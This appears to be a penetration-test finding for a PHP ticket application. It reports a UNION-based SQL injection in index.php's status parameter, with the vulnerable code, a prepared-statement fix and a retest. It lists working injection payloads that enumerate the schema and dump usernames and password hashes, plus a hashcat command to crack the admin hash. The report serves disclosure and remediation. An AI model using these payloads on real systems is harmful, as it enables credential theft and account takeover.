# In-band SQL Injection (UNION-based) — index.php

- Severity / CVSS vector: Critical — AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N (~8.8)
- Affected file and parameter: `index.php`, GET parameter `status`

## Description
The ticket list page builds its SQL query by concatenating the `status`
parameter directly into the query string, so an attacker can break out of
the intended `WHERE` clause and `UNION` in an arbitrary `SELECT`.

## Vulnerable code (why it happens)
```php
// index.php
$where = $u['role'] === 'admin' ? '1' : 'user_id=' . (int)$u['id'];
$sql = "SELECT id, title, status FROM tickets WHERE $where AND status='$status'";
foreach ($db->query($sql) as $t) { ... }
```
`$status` is never escaped or bound as a parameter, and database errors are
also echoed back, which made confirming the injection point trivial.

## Steps to reproduce
1. Log in as `user`.
2. Confirm the injection point with a syntax-breaking value:
   `index.php?status=xyz'` → returns a visible "Database error" with part
   of the SQL in it.
3. Find the column count with `ORDER BY`:
   `index.php?status=open' ORDER BY 1-- -` through `ORDER BY 4-- -` — the
   query errors out at 4, so it selects 3 columns.
4. Find which column is rendered on the page:
   `index.php?status=xyz' UNION SELECT 1,2,3-- -` — column 2 appears where
   the ticket title normally does.
5. Enumerate the schema instead of guessing table/column names:
   `index.php?status=xyz' UNION SELECT 1,table_name,3 FROM
   information_schema.tables WHERE table_schema=database()-- -` lists
   `users`, `tickets`, `replies`; then
   `... FROM information_schema.columns WHERE table_name='users'-- -`
   lists `id, username, password, role`.
6. Exfiltrate credentials with a UNION matching the 3 selected columns:
   `index.php?status=' UNION SELECT id,username,password FROM users-- -`
7. The `admin` row's username and password hash appear in the ticket list
   (screenshot: `sqli-union.png`).

## Impact
Full read access to the `users` table (and any other table) from an
authenticated low-privilege account — directly leads to credential theft
and admin impersonation (see the cracking step below).

## Remediation
```diff
- $sql = "SELECT id, title, status FROM tickets WHERE $where AND status='$status'";
- foreach ($db->query($sql) as $t) { ... }
+ $sql = "SELECT id, title, status FROM tickets WHERE $where AND status=?";
+ $st = $db->prepare($sql);
+ $st->bind_param('s', $status);
+ $st->execute();
+ foreach ($st->get_result() as $t) { ... }
```
A prepared statement with a bound parameter means `$status` is always
treated as data, never as part of the SQL grammar; verbose DB errors were
also removed from the response.

## Retest on the fixed version
`index.php?status=' UNION SELECT id,username,password FROM users-- -` on
`8081` returns an empty ticket list (no syntax error, no leaked rows).

## Cracking the recovered hash (end-to-end impact)
The leaked value is a SHA-256 hash (e.g. of `admin`'s password). With the
included `wordlist.txt`:
```
hashcat -m 1400 -a 0 admin_hash.txt wordlist.txt
```
recovers the plaintext password, which can then be used to log in as
`admin` directly — demonstrating the full chain from SQLi to account
takeover, not just data exposure.
